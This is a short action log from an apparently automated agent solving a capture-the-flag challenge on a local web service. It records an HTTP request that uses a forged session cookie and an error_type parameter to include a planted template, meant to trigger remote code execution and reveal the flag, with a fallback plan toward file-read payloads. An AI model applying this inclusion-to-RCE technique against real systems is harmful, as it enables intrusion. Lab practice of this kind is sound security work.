# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若200且含flag则完成；若500则停止RCE链盲试，改用纯文件读取payload或结束当前子任务","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"headers\": \"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4\", \"https\": \"auto\", \"keyword\": \"flag\", \"method\": \"GET\", \"query-params\": \"error_type=images/rce_self.html\u0026error_message=test\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32788/error\"}","identifier":"trigger_self_init_rce_include","next_movements":[{"id":"try_self_init_globals_chain","op":"done"}]}
```

